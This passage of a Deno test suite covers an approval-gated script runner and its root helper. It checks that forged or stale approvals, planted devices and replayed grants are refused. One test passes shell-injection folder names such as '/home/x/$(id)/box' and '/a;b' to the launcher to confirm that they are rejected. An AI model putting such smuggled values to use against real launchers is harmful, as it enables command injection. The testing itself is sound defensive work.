  ];
  for (const time of forged) {
    const r = await w.ask("echo never");
    await w.state(w.laptop, { type: "decide", request: r.hash, run: true, at: Date.now(), time });
    const no = await door.run(r.hash);
    assert("declined" in no && body(no.declined).over === true && body(no.declined).why!.includes(STALE));
    await assertRejects(() => door.run(r.hash), "over");
  }
  // (a window that comes with such a yes is no window)
  const dud = await w.ask("true");
  await w.state(w.laptop, { type: "decide", request: dud.hash, run: true, at: Date.now(), time: forged[0], grant: { level: "you", until: Date.now() + 10 * minutes, after: dud.hash, list: w.roster.after } });
  const none = await door.run((await w.ask("echo no window")).hash);
  assert("declined" in none && body(none.declined).why === CLOSED);
  // a window is as long as it was given for, counted the same way: its length is `until` less `at`, and no date in it is asked
  const long = await w.ask("true"), at = Date.now() - 300 * 24 * 60 * minutes;
  await w.state(w.laptop, { type: "decide", request: long.hash, run: true, at, time: await w.time(), grant: { level: "you", until: at + 10 * minutes, after: long.hash, list: w.roster.after } });
  assert("started" in await meanwhile({ up: 9 * minutes }, async () => door.run((await w.ask("true")).hash)));
  const late = await meanwhile({ up: 11 * minutes }, async () => door.run((await w.ask("true")).hash));
  assert("declined" in late && body(late.declined).why === CLOSED);
  door.close();
  w.close();
});

Deno.test("door: for root a yes lives by the same clock: root's own helper counts how long the computer has been up since the door's running time the yes names", async () => {
  const w = await world();
  const helper = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub] });
  const plain = await w.ask("true"), held = await w.ask("id -u", { sudo: true }), opener = await w.ask("true", { sudo: true });
  await w.decide(plain.hash, true);
  await w.decide(held.hash, true);
  await w.grant(opener.hash, "sudo", 15);
  const covered = await w.ask("echo under the window", { sudo: true });
  await helper.review();
  helper.close();
  // it keeps no note of a yes: how old one is stands in the yes itself, and the helper may see it for the first
  // time at any later moment without that gaining anyone anything
  assertEquals((await readJournal(`${w.dir}/helper/door.log`)).map((r) => JSON.parse(r).k).filter((k) => k !== "pin"), []);
  // sixteen minutes of the computer being up later, with the time of day set back to the moment they were signed
  // (someone who can answer for the time service, and can call root's helper): both are over, for a helper that
  // has seen them before and for one that sees them only now
  await meanwhile({ up: 16 * minutes, now: -16 * minutes }, async () => {
    const later = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub] });
    await assertRejects(() => later.execute(held.hash), STALE);
    await assertRejects(() => later.execute(covered.hash), CLOSED);
    later.close();
    const never = await w.open("helper-that-never-saw-them", { asRoot: true, trusted: [w.laptop.pub] });
    await assertRejects(() => never.execute(held.hash), STALE);
    await assertRejects(() => never.execute(covered.hash), CLOSED);
    never.close();
  });
  // and after the computer was started anew
  await meanwhile({ boot: "0f0f0f0f-aaaa-bbbb-cccc-121212121212" }, async () => {
    const later = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub] });
    await assertRejects(() => later.execute(covered.hash), CLOSED);
    later.close();
  });
  // in time, on the same start of the computer, they run
  const now = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], permit: await w.permit(covered.hash, opener.hash) });
  assertEquals((await now.execute(covered.hash)).output, "under the window\n");
});

/** A stand-in for `sudo -n io-sudo`: the helper as a program of its own, speaking as src/exec/sudo.ts does. */
async function helperProgram(w: Awaited<ReturnType<typeof world>>): Promise<string[]> {
  const stub = `${w.dir}/helper.ts`, src = new URL("../src/exec/door.ts", import.meta.url).href, bytes = new URL("../src/core/bytes.ts", import.meta.url).href;
  await Deno.writeTextFile(stub, `
    import { clock, Door } from ${JSON.stringify(src)};
    import { unb64, unutf8 } from ${JSON.stringify(bytes)};
    const up = clock.up; clock.up = () => up() + 24 * 3_600_000; // (the tests' computer, as test/doorworld.ts has it)
    const arg = (n: string) => (Deno.args.indexOf("--" + n) >= 0 ? Deno.args[Deno.args.indexOf("--" + n) + 1] : undefined);
    const request = arg("request")!, permitText = arg("permit"), say = (o: unknown) => console.log(JSON.stringify(o));
    const permit = permitText ? JSON.parse(unutf8.decode(unb64(permitText))) : undefined;
    try {
      const door = await Door.open({ logs: ${JSON.stringify(w.dir)}, own: ${JSON.stringify(w.dir + "/helper")}, boxId: ${JSON.stringify(w.box.id)}, root: ${JSON.stringify(w.box.root.pub)}, asRoot: true, trusted: [${JSON.stringify(w.laptop.pub)}], permit });
      if (Deno.args.includes("--review")) { await door.review(); say({ reviewed: true }); Deno.exit(0); }
      const before = await door.ran(request);
      if (before) { say({ already: before }); Deno.exit(0); }
      if (Deno.args.includes("--ran")) { say({ none: true }); Deno.exit(0); }
      (async () => { const b = new Uint8Array(64); while (await Deno.stdin.read(b) !== null); while (!door.stop(request)) await new Promise((r) => setTimeout(r, 100)); })();
      say(await door.execute(request, (grant?: string) => say({ started: true, grant })));
    } catch (e) { say("over" in (e as object) ? { refused: (e as Error).message, over: (e as { over: boolean }).over } : { failed: (e as Error).message }); }
    Deno.exit(0);
  `);
  return [Deno.execPath(), "run", "--quiet", "--config", new URL("../deno.json", import.meta.url).pathname, "-A", stub];
}

Deno.test("door: a script that asks for root goes to the sudo helper; the door's start is its word only once root has begun, and root's no is a refusal", async () => {
  const w = await world();
  const root = await w.ask("id -u", { sudo: true });
  await w.decide(root.hash, true);
  // no helper to reach: the door says why, in the words of whoever started it (how to install it, say), and that is that
  const without = await w.open("door-without", { helper: "This script needs root: install the helper with …" });
  const none = await without.run(root.hash);
  assert("declined" in none && body(none.declined).why === "This script needs root: install the helper with …");
  await assertRejects(() => without.run(root.hash), "over");
  // with one: a full 64 KiB of output, which is more than that once it is written as JSON: all of it arrives
  const door = await w.open("door-with-helper", { helper: await helperProgram(w) });
  const big = await w.ask("head -c 70000 /dev/zero | tr '\\0' '\"'", { sudo: true });
  await w.decide(big.hash, true);
  const r = said((await w.run(big.hash, door)).result);
  assertEquals([r.outcome, r.output === '"'.repeat(65536), r.bytes], ["ran", true, 70000]);
  // "stop" reaches a script the door cannot signal
  const long = await w.ask("echo root is going; sleep 30", { sudo: true });
  await w.decide(long.hash, true);
  let longStarted = false;
  const unsub = door.follow((s) => {
    const b = JSON.parse(s.text);
    if (b.type === "start" && b.request === long.hash) longStarted = true;
  });
  const running = w.run(long.hash, door);
  for (let i = 0; i < 100 && !longStarted; i++) await sleep(50);
  unsub();
  await sleep(300);
  assert(door.stop(long.hash));
  const stopped = said((await running).result);
  assertEquals([stopped.outcome, stopped.output], ["stopped", "root is going\n"]);
  // root's own door would not (a device kept by one that left is on its own and does not count for root):
  // nothing ran, no start was said, and the refusal is the door's signed word, kept until the chat holds it
  const mid = await generate(), alone = await generate();
  await w.state(w.laptop, { type: "device.add", key: mid.pub, name: "mid", after: w.roster.after });
  await w.state(mid, { type: "device.add", key: alone.pub, name: "alone", after: w.roster.after });
  await w.state(mid, { type: "device.remove", id: mid.id, keep: [alone.id] });
  const no = await w.ask("id -u", { sudo: true });
  await w.decide(no.hash, true, alone);
  const begun = await door.run(no.hash);
  assert("declined" in begun && body(begun.declined).why!.includes("Root needs a yes from one of your devices"));
  assertEquals((await door.backlog()).signed.filter((s) => body(s).type === "declined").map((s) => s.text), [begun.declined.text]);
  // someone who calls root's helper directly, before the door: it runs once, as signed; the door then signs how it
  // ended by root's own record, and says the output was not kept
  const direct = await w.ask("echo straight to the helper", { sudo: true });
  await w.decide(direct.hash, true);
  const helper = await helperProgram(w);
  const permitArg = b64(utf8.encode(JSON.stringify(await w.permit(direct.hash))));
  const called = new Deno.Command(helper[0], { args: [...helper.slice(1), "--request", direct.hash, "--permit", permitArg], stdin: "piped", stdout: "null" }).spawn();
  await called.status; // (its input stays open while it runs: closing it is how a script is stopped)
  await called.stdin.close().catch(() => {});
  const after = said((await w.run(direct.hash, door)).result);
  assertEquals([after.outcome, after.output, after.lost], ["ran", undefined, true]);
  await door.shutdown();
});

Deno.test("door: what root began is never signed off as not run: before its last word that it would not run a script for root, the door asks root's record, and signs how that ended", async () => {
  const w = await world();
  const helper = await helperProgram(w), mark = (name: string) => `${w.dir}/${name}`;
  const rootHas = async (hash: string) => (await readJournal(`${w.dir}/helper/door.log`)).map((r) => JSON.parse(r)).filter((r) => r.request === hash).map((r) => r.k);
  // a door that dies after root began the script and before its own record had the start (here: that write fails)
  const lose = async (own: string, hash: string) => {
    const door = await w.open(own, { helper }), append = Journal.prototype.append;
    Journal.prototype.append = function (this: Journal, r: string) {
      return r.includes('"k":"start"') && r.includes(hash) ? Promise.reject(new Error("the door is gone")) : append.call(this, r);
    };
    try {
      await assertRejects(() => door.run(hash), "the door is gone");
    } finally {
      Journal.prototype.append = append;
    }
    for (let i = 0; i < 100 && !await Deno.stat(mark("began")).then(() => true, () => false); i++) await sleep(50);
    door.stop(hash); // (its process ends: the helper's input closes)
    for (let i = 0; i < 100 && !(await rootHas(hash)).includes("end"); i++) await sleep(50);
    door.close();
  };
  // 1. the next door comes to it once the yes is no longer good: after the computer was up longer, or started anew
  for (const [own, later] of [["door-a", { up: 16 * minutes }], ["door-b", { boot: "0f0f0f0f-aaaa-bbbb-cccc-121212121212" }]] as const) {
    await Deno.remove(mark("began")).catch(() => {});
    const req = await w.ask(`touch ${mark("began")}; sleep 30`, { sudo: true });
    await w.decide(req.hash, true);
    await lose(own, req.hash);
    assertEquals(await rootHas(req.hash), ["start", "end"]);
    await meanwhile(later, async () => {
      const again = await w.open(own, { helper });
      const r = said((await w.run(req.hash, again)).result);
      assertEquals([r.outcome, r.lost], ["stopped", true]);
      again.close();
    });
  }
  // 2. called directly while its yes was good, and the door asked after its yes ran out: root's record, not "not run"
  const direct = await w.ask(`echo it ran > ${mark("direct")}`, { sudo: true });
  await w.decide(direct.hash, true);
  const permitArg = b64(utf8.encode(JSON.stringify(await w.permit(direct.hash))));
  const called = new Deno.Command(helper[0], { args: [...helper.slice(1), "--request", direct.hash, "--permit", permitArg], stdin: "piped", stdout: "null" }).spawn();
  await called.status;
  await called.stdin.close().catch(() => {});
  // 3. one that root never began is refused for good, as before (and one root runs for someone else right now gets
  // the final refusal that says so, below)
  const never = await w.ask(`touch ${mark("never")}`, { sudo: true });
  await w.decide(never.hash, true);
  await meanwhile({ up: 16 * minutes }, async () => {
    const door = await w.open("door-c", { helper });
    const r = said((await w.run(direct.hash, door)).result);
    assertEquals([r.outcome, r.lost], ["ran", true]);
    const no = await door.run(never.hash);
    assert("declined" in no && body(no.declined).over === true && !!body(no.declined).why?.includes(STALE), JSON.stringify(no));
    door.close();
  });
  const long = await w.ask("sleep 30", { sudo: true });
  await w.decide(long.hash, true);
  const holding = new Deno.Command(helper[0], { args: [...helper.slice(1), "--request", long.hash, "--permit", b64(utf8.encode(JSON.stringify(await w.permit(long.hash))))], stdin: "piped", stdout: "piped" }).spawn();
  const lines = holding.stdout.pipeThrough(new TextDecoderStream()).getReader();
  assert((await lines.read()).value?.includes('"started":true'));
  await meanwhile({ up: 16 * minutes }, async () => {
    const door = await w.open("door-d", { helper });
    const no = await door.run(long.hash);
    assert("declined" in no && body(no.declined).over === true && body(no.declined).why!.startsWith("Root's helper is running this script already"), JSON.stringify(no));
    door.close();
  });
  await holding.stdin.close();
  await lines.cancel();
  await holding.status;
  assertEquals(await Deno.stat(mark("never")).then(() => true, () => false), false);
  w.close();
});

Deno.test("door: the helper runs only scripts that asked for root, with root's plain environment, and two do not wait on each other", async () => {
  const w = await world();
  // (the laptop was a device when the helper was installed: the person confirmed it then)
  const helper = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub] });
  const plain = await w.ask("true");
  await w.decide(plain.hash, true);
  await assertRejects(() => helper.execute(plain.hash), "asked for root");
  helper.close();
  // root's own search path, whatever the caller's was (here it is not root: the path shows it)
  const root2 = await w.ask('echo "as the helper: $PATH"', { sudo: true });
  await w.decide(root2.hash, true);
  const h2 = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], permit: await w.permit(root2.hash) });
  assertEquals((await h2.execute(root2.hash)).output, "as the helper: /usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n");
  await assertRejects(() => h2.run(root2.hash), "no key"); // it runs; signing is the door's
  h2.close();
  // each helper lets go of its record while its script runs
  const slow = await w.ask("sleep 2; echo slow", { sudo: true }), quick = await w.ask("echo quick", { sudo: true });
  await w.decide(slow.hash, true), await w.decide(quick.hash, true);
  const hSlow = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], permit: await w.permit(slow.hash) });
  const t0 = Date.now(), first = hSlow.execute(slow.hash);
  await sleep(300);
  const other = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], permit: await w.permit(quick.hash) });
  assertEquals((await other.execute(quick.hash)).output, "quick\n");
  assert(Date.now() - t0 < 1500, "the quick script waited for the slow one");
  // asked for one that runs right now under another helper, it says so (it does not call it interrupted)
  assertEquals(await other.ran(slow.hash), "running");
  await assertRejects(() => other.execute(slow.hash), "already run");
  other.close(); // (in real life each helper is a process of its own, and ends here)
  assertEquals((await first).output, "slow\n");
  assertEquals((await hSlow.ran(slow.hash) as { outcome: string }).outcome, "ran");
  hSlow.close();
});

Deno.test("door: the helper uses the same frozen dependencies as the release and the extension", async () => {
  const { HELPER_CONFIG, HELPER_LOCK } = await import("../src/exec/sudo.ts");
  for (const path of ["../", "../app/"]) {
    const config = JSON.parse(await Deno.readTextFile(new URL(path + "deno.json", import.meta.url)));
    const lock = JSON.parse(await Deno.readTextFile(new URL(path + "deno.lock", import.meta.url)));
    assertEquals(config.lock, HELPER_CONFIG.lock);
    assertEquals(Object.entries(config.imports).sort(), Object.entries(HELPER_CONFIG.imports).sort());
    assertEquals(lock, HELPER_LOCK);
  }
});

Deno.test("door: the helper starts under the permissions it is installed with, and its launcher takes no path as shell", async () => {
  // as its launcher starts it (minus sudo): if a permission it needs were missing, it would say that, not this
  const { HELPER_CONFIG, HELPER_DIRS, HELPER_FILES, HELPER_LOCK, helperFlags, helperLauncher, sudoHome } = await import("../src/exec/sudo.ts");
  const id43 = "A".repeat(42) + "Q";
  const flags = helperFlags({ box: id43, logs: "/nonexistent" });
  assert(flags.includes("--frozen") && flags.includes("--cached-only") && !flags.includes("--no-lock"));
  // Only the files the installer stages should be available. Running from the source tree masks missing imports.
  const stage = await Deno.makeTempDir();
  try {
    for (const d of HELPER_DIRS) await Deno.mkdir(stage + d, { recursive: true });
    for (const f of HELPER_FILES) await Deno.copyFile(new URL("../src/" + f, import.meta.url), stage + "/src/" + f);
    await Deno.writeTextFile(stage + "/deno.json", JSON.stringify(HELPER_CONFIG));
    await Deno.writeTextFile(stage + "/deno.lock", JSON.stringify(HELPER_LOCK));
    const runFlags = flags.map((f) => f.replace(sudoHome(id43), stage));
    const out = await new Deno.Command(Deno.execPath(), {
      args: ["run", ...runFlags, stage + "/src/exec/sudo.ts", "--review"],
      cwd: stage, stdout: "piped", stderr: "piped",
    }).output();
    assertEquals(new TextDecoder().decode(out.stdout).trim(), '{"failed":"the helper is not running as root"}', new TextDecoder().decode(out.stderr));
    assertEquals(out.code, 1, "a review that could not be done says so with its exit status");
  } finally {
    await Deno.remove(stage, { recursive: true });
  }
  // a folder whose name could be read as shell, or as a second folder, is refused when the launcher is made
  for (const logs of ["/home/tom/My Io/m/box", "/home/x/$(id)/box", "/a,/etc", "/a;b", "relative/box"]) {
    let refused = false;
    try {
      helperLauncher({ box: id43, logs });
    } catch {
      refused = true;
    }
    assert(refused, logs);
  }
  assert(helperLauncher({ box: id43, logs: "/home/tom/.io/m/box" }).includes("'--allow-read=/home/tom/.io/m/box,"));
});

Deno.test("door: for root, only devices the person confirmed count, and those they let in: never the computer's own key, a device it lets in later, or one that was only kept", async () => {
  const w = await world();
  const helper = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub] });
  // the computer's own key is a file any program running as the person can read: it cannot approve at all
  const one = await w.ask("id -u", { sudo: true });
  await assertRejects(() => w.decide(one.hash, true, w.box.root), "only adds and removes devices");
  // nor can it make a device of its own and have that one approve for root: such a device is in, and the ordinary
  // door takes its yes for scripts that run as the person, but the helper does not for root
  const planted = await generate();
  await w.state(w.box.root, { type: "device.add", key: planted.pub, name: "planted", after: w.roster.after });
  await w.decide(one.hash, true, planted);
  await assertRejects(() => helper.execute(one.hash), "Root needs a yes from one of your devices");
  const two = await w.ask("id -u", { sudo: true });
  await w.grant(two.hash, "sudo", 15, planted);
  const three = await w.ask("id -u", { sudo: true });
  await assertRejects(() => helper.execute(three.hash), "Root needs a yes from one of your devices");
  const user = await w.ask("echo as the person");
  await w.decide(user.hash, true, planted);
  // in Revision 5, the non-root door also rejects unauthorized computer-key additions after bootstrap
  await assertRejects(() => w.run(user.hash), "matching Door intent");
  // a device the laptop lets in counts, as the laptop does: its place goes back to a device confirmed at install
  const phone = await generate();
  await w.state(w.laptop, { type: "device.add", key: phone.pub, name: "phone", after: w.roster.after });
  const four = await w.ask("echo from the phone", { sudo: true });
  await w.decide(four.hash, true, phone);
  helper.close();
  const h4 = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], permit: await w.permit(four.hash) });
  assertEquals((await h4.execute(four.hash)).output, "from the phone\n");
  h4.close();
  // one the laptop keeps when it removes the planted device is the laptop's from then on; but a yes it gave before
  // that was not a yes for root when it was given, and does not become one
  const under = await generate();
  await w.state(planted, { type: "device.add", key: under.pub, name: "under the planted one", after: w.roster.after });
  const five = await w.ask("echo early", { sudo: true });
  await w.decide(five.hash, true, under);
  await w.state(w.laptop, { type: "device.remove", id: planted.id, keep: [under.id] });
  const h5 = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub] });
  await assertRejects(() => h5.execute(five.hash), "Root needs a yes");
  h5.close();
  const six = await w.ask("echo kept", { sudo: true });
  await w.decide(six.hash, true, under);
  const h6 = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], permit: await w.permit(six.hash) });
  assertEquals((await h6.execute(six.hash)).output, "kept\n");
  h6.close();
  // a device that was only kept by one that left has nobody who signed for it: it does not count for root
  const child = await generate();
  await w.state(phone, { type: "device.add", key: child.pub, name: "child", after: w.roster.after });
  await w.state(phone, { type: "device.remove", id: phone.id, keep: [child.id] });
  const seven = await w.ask("echo on its own", { sudo: true });
  await w.decide(seven.hash, true, child);
  const h7 = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub] });
  await assertRejects(() => h7.execute(seven.hash), "Root needs a yes");
  h7.close();
});

Deno.test("door: installing the helper again keeps who was confirmed and asks only about what is new, each device on its own", async () => {
  const w = await world();
  const { confirmed } = await import("../src/exec/sudo.ts");
  const asked: string[] = [], ask = (yes: string[]) => (d: { name: string }) => (asked.push(d.name), yes.includes(d.name));
  const phone = await generate(), planted = await generate(), under = await generate();
  await w.state(w.laptop, { type: "device.add", key: phone.pub, name: "phone", after: w.roster.after });
  await w.state(w.box.root, { type: "device.add", key: planted.pub, name: "planted", after: w.roster.after });
  await w.state(planted, { type: "device.add", key: under.pub, name: "under", after: w.roster.after });
  // a first install: what the laptop let in counts with the laptop and is not asked about; the rest is, one by one
  let trusted = await confirmed(w.roster, [], ask(["laptop"]));
  assertEquals([asked.splice(0), trusted], [["laptop", "planted", "under"], [w.laptop.pub]]);
  // installed again: who was confirmed is not asked again; a yes to one covers what it let in
  trusted = await confirmed(w.roster, trusted, ask(["planted"]));
  assertEquals([asked.splice(0), trusted], [["planted"], [w.laptop.pub, planted.pub]]);
  // a confirmed device that has been removed since is not pinned again, and nothing is asked
  await w.state(w.laptop, { type: "device.remove", id: planted.id });
  assertEquals([await confirmed(w.roster, trusted, ask([])), asked], [[w.laptop.pub], []]);
});

Deno.test("door: the helper holds the log to the entry its person was shown at install, whatever else it has on record", async () => {
  const w = await world();
  const shown = { seq: w.roster.seq, hash: w.roster.head };
  const helper = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], pinned: shown });
  await helper.review(); // (its own record has a mark from here on)
  helper.close();
  assertEquals(lastMark(await readJournal(`${w.dir}/helper/door.log`)), shown);
  // installed again from a list this log does not hold: its own older mark is in the log, and still it refuses
  const other = await w.open("helper", { asRoot: true, trusted: [w.laptop.pub], pinned: { seq: shown.seq, hash: "A".repeat(43) } });
  await assertRejects(() => other.review(), "no longer contains");
  other.close();
  // and one shown a list longer than the log is
  const ahead = await w.open("helper2", { asRoot: true, trusted: [w.laptop.pub], pinned: { seq: shown.seq + 1, hash: "A".repeat(43) } });
  await assertRejects(() => ahead.review(), "no longer contains");
});

Deno.test("door: it says, signed and in answer to the question it was asked, how far it has read; it reads on from there, and a read that fails is tried again", async () => {
  const w = await world();
  const c0 = await w.door.checkpoint("first-question");
  assert(await verifyCheckpoint(w.box.root.pub, w.box.id, c0));
  assertEquals([c0.box, c0.chat.seq, c0.nonce], [{ seq: w.roster.seq, hash: w.roster.head }, -1, "first-question"]);
  const req = await w.ask("true");
  await w.decide(req.hash, true);
  const c1 = await w.door.checkpoint();
  assertEquals([c1.box.hash, c1.chat, c1.nonce], [w.roster.head, { seq: 0, hash: req.hash }, ""]);
  assert(c1.at >= c0.at && await verifyCheckpoint(w.box.root.pub, w.box.id, c1));
  // an append that is still being written is not read as damage, nor half of it as an entry
  w.close();
  const whole = await Deno.readFile(`${w.dir}/chat.log`);
  const j = await Journal.open(`${w.dir}/chat.log`);
  await j.append((await makeEntry(req.hash, 1, lead, spell({ type: "say", text: "x".repeat(5000) }))).raw);
  j.close();
  const grown = await Deno.readFile(`${w.dir}/chat.log`);
  await Deno.writeFile(`${w.dir}/chat.log`, grown.subarray(0, whole.length + 1000)); // the write is half done
  assertEquals((await w.door.checkpoint()).chat.seq, 0);
  await Deno.writeFile(`${w.dir}/chat.log`, grown);
  // a file that cannot be read for a moment is not a verdict on the logs: the next read finds it
  await Deno.chmod(`${w.dir}/chat.log`, 0o000);
  await assertRejects(() => w.door.checkpoint());
  await Deno.chmod(`${w.dir}/chat.log`, 0o600);
  assertEquals((await w.door.checkpoint()).chat.seq, 1);
  assertEquals(w.broken.length, 0);
  // what it committed to is on its own record: a later Io's kind of record there stops an older door, it is not skipped
  w.door.close();
  const own = await Journal.open(`${w.dir}/door/door.log`);
  assert(own.records.some((r) => JSON.parse(r).k === "pin" && JSON.parse(r).chat?.seq === 1));
  await own.append(JSON.stringify({ k: "something-newer", request: req.hash }));
  own.close();
  await assertRejects(() => w.open(), "another Io wrote there");
});

Deno.test("door: a door that is killed outright leaves nothing running for long: the next one ends it before it says the script was cut short", async () => {
  const dir = await Deno.makeTempDir(), marker = `${dir}/went-on`;
  const fixture = new URL("./fixtures/door_killed.ts", import.meta.url).pathname;
  // (with the door's own permissions: what it needs to know of the computer's processes, it has to be able to ask so)
  const out = await new Deno.Command(Deno.execPath(), { args: [...shipped(dir), fixture, dir, marker], stdout: "piped", stderr: "piped" }).output();
  assertEquals(new TextDecoder().decode(out.stdout).trim(), "running", new TextDecoder().decode(out.stderr));
  const was = JSON.parse(await Deno.readTextFile(`${dir}/world.json`)) as { box: string; request: string; root: Secret };
  const root = await importSecret(was.root);
  const door = await Door.open({ logs: dir, own: `${dir}/door`, boxId: was.box, root: root.pub, key: root });
  assertEquals((await door.backlog()).signed.map(said).map((r) => [r.request, r.outcome]), [[was.request, "interrupted"]]);
  await sleep(2200);
  assert(!await Deno.stat(marker).then(() => true, () => false), "the script went on after the door said it was cut short");
  door.close();
});

Deno.test("door: what an earlier door left is ended only if it is the very group that door started: a number given out again since is left alone", async () => {
  const w = await world();
  w.door.close();
  // something of the person's own, running in a group whose number an earlier door's record happens to hold
  const other = new Deno.Command("/usr/bin/setsid", { args: ["sleep", "20"], stdin: "null", stdout: "null", stderr: "null" }).spawn();
  const record = await Journal.open(`${w.dir}/door/door.log`);
  await record.append(JSON.stringify({ k: "start", request: "A".repeat(43), at: Date.now(), head: w.roster.head }));
  await record.append(JSON.stringify({ k: "group", request: "A".repeat(43), pid: other.pid, boot: await clock.boot(), started: "1" }));
  record.close();
  const again = await w.open();
  const ended = await Promise.race([other.status.then(() => true), sleep(500).then(() => false)]);
  other.kill("SIGKILL");
  await other.status;
  again.close();
  assert(!ended, "the door ended a group it never started");
});

Deno.test("door: sixteen at once means sixteen, however they are asked for; a passing refusal stored late takes nothing the door keeps", async () => {
  const w = await world();
  const many = [];
  for (let i = 0; i < MAX_RUNNING + 6; i++) many.push(await w.ask("sleep 20"));
  for (const r of many) await w.decide(r.hash, true);
  // all asked for in the same instant: the count is taken where a request is taken, before anything is waited for
  const begun = await Promise.allSettled(many.map((r) => w.door.run(r.hash)));
  assertEquals(begun.filter((b) => b.status === "fulfilled").length, MAX_RUNNING);
  assert(begun.every((b) => b.status === "fulfilled" || String(b.reason.message).includes("has to wait")));
  await w.door.shutdown();
  // a request the door first would not run under a window that had closed, and then ran on its own approval: the
  // old refusal, stored by the daemon only now, is not the end of that request, and the kept result stays kept
  const v = await world();
  const opener = await v.ask("true");
  await v.grant(opener.hash, "you", 10, v.laptop, Date.now() + 5 * minutes); // (dated ahead: no window)
  const req = await v.ask("echo kept");
  const no = await v.door.run(req.hash);
  assert("declined" in no && body(no.declined).over === undefined);
  await v.record(no.declined);
  await v.decide(req.hash, true);
  const { result } = await v.run(req.hash);
  assertEquals((await v.door.backlog()).signed.filter((x) => body(x).type === "result"), [result]);
  await v.record(result);
  assertEquals((await v.door.backlog()).signed, []);
});

/** A stand-in for root's helper that says what the test wants, call after call (the door reads its lines, and trusts none of them for more than they say). */
async function scripted(dir: string, calls: unknown[][]): Promise<string[]> {
  const file = `${dir}/helper-script.ts`, count = `${dir}/helper-calls`;
  await Deno.writeTextFile(count, "0");
  await Deno.writeTextFile(file, `
    if (Deno.args.includes("--review")) Deno.exit(0); // (the door has it read the log at every yes: not one of the calls counted here)
    const calls = ${JSON.stringify(calls)}, n = +Deno.readTextFileSync(${JSON.stringify(count)});
    Deno.writeTextFileSync(${JSON.stringify(count)}, String(n + 1));
    for (const line of calls[Math.min(n, calls.length - 1)]) {
      if (typeof line === "number") await new Promise((r) => setTimeout(r, line));
      else console.log(JSON.stringify(line));
    }
  `);
  return [Deno.execPath(), "run", "--quiet", "-A", file];
}

Deno.test("door: root's judgement, root's trouble and what root ran under are three things, and the door says each as it is", async () => {
  const w = await world();
  const opener = await w.ask("true", { sudo: true });
  await w.grant(opener.hash, "sudo", 15);
  const under = await w.ask("id -u", { sudo: true }), again = await w.ask("id -u", { sudo: true });
  // the helper would not, and says the request is not over by that (a window it does not take): the door's refusal
  // leaves the request open, and nothing of it is on the door's record as started
  const first = await w.open("door-a", { helper: await scripted(w.dir, [[{ refused: "Root does not take that window.", over: false }]]) });
  const no = await first.run(under.hash);
  assert("declined" in no && body(no.declined).over === undefined && body(no.declined).why!.includes("Root does not take that window."));
  assertEquals((await first.backlog()).signed, []);
  await w.record(no.declined);
  // decided on its own, it runs: the helper says under what, and that is what the door signs (not what it would have picked)
  await w.decide(under.hash, true);
  first.close();
  const second = await w.open("door-b", { helper: await scripted(w.dir, [[400, { started: true, grant: opener.hash }, { outcome: "ran", exit: 0, output: "0\n" }]]) });
  const running = w.run(under.hash, second);
  await sleep(150);
  // (while root has not said that it began, nobody is told of a start)
  assertEquals((await second.backlog()).signed.filter((x) => body(x).type === "start"), []);
  const { started, result } = await running;
  assertEquals([body(started).grant, said(result).grant, said(result).output], [opener.hash, opener.hash, "0\n"]);
  await w.record(started), await w.record(result);
  second.close();
  // trouble is not a refusal: asked once more, and when that fails too nothing is known and nothing is on record;
  // asked again later, it runs
  const third = await w.open("door-c", { helper: await scripted(w.dir, [[{ failed: "disk full" }], [], [{ started: true }, { outcome: "ran", exit: 0, output: "later\n" }]]) });
  await w.decide(again.hash, true);
  await assertRejects(() => third.run(again.hash), "did not answer");
  assertEquals((await third.backlog()).signed, []);
  assertEquals(said((await w.run(again.hash, third)).result).output, "later\n");
  third.close();
});

Deno.test("door: what it read before an entry it refuses is pinned all the same: a removal read in the same breath cannot be taken back", async () => {
  const w = await world();
  await w.door.review();
  const phone = await generate();
  await w.state(w.laptop, { type: "device.add", key: phone.pub, name: "phone", after: w.roster.after });
  await w.state(w.laptop, { type: "device.remove", id: phone.id });
  w.close();
  // (the daemon appends something that is no entry right after the removal)
  const log = await Journal.open(`${w.dir}/box.log`);
  await log.append("[not an entry]");
  log.close();
  await assertRejects(() => w.door.review(), "malformed entry");
  assertEquals(w.broken.length, 1);
  w.door.close();
  // the door starts again; the log has been cut back to before the removal
  await rewrite(`${w.dir}/box.log`, (records) => records.slice(0, -2));
  await assertRejects(async () => (await w.open()).review(), "no longer contains");
});

Deno.test("door grants: a challenge lasts its minute of the computer's running time, whatever the clock says: a grant made on it after that is refused, though the clock was set back as far", async () => {
  const w = await world();
  const authority = w.door.authority!, req = await w.ask("echo late");
  const yes = await statement(w.laptop, w.box.id, { type: "decide", request: req.hash, run: true, at: Date.now(), time: await w.time() });
  const granted = async (ch: DoorChallenge) =>
    encodeSignedGrant(await signGrant(w.laptop.party, doorKey(w.laptop), {
      action: "decide.allow", boxFp: w.box.root.party.fp, argsDigest: await grantArgs("decide.allow", utf8.encode(yes.text)),
      rosterHead: unb64(w.roster.after), challenge: unb64(ch.challenge), bootId: unb64(ch.bootId), expiresMs: ch.expiresMs,
    }));
  const old = await authority.issue(w.roster, w.laptop.id, "decide.allow");
  // the computer runs on for a minute and a second, and its clock is set back by as much: by the time of day, the
  // challenge was given a moment ago
  const up = clock.up;
  clock.up = () => up() + 61_000;
  try {
    await assertRejects(async () => authority.authorize(w.roster, w.laptop.id, yes.text, yes.sig, await granted(old)), "unavailable challenge");
    assert(!authority.hasStatement(w.laptop.id, yes.sig));
    // one given now is good for its own minute
    await authority.authorize(w.roster, w.laptop.id, yes.text, yes.sig, await granted(await authority.issue(w.roster, w.laptop.id, "decide.allow")));
    assert(authority.hasStatement(w.laptop.id, yes.sig));
  } finally {
    clock.up = up;
  }
});

Deno.test("door: an owner approval binds one signed addition, its deadline and the reviewed roster, including across a restart", async () => {
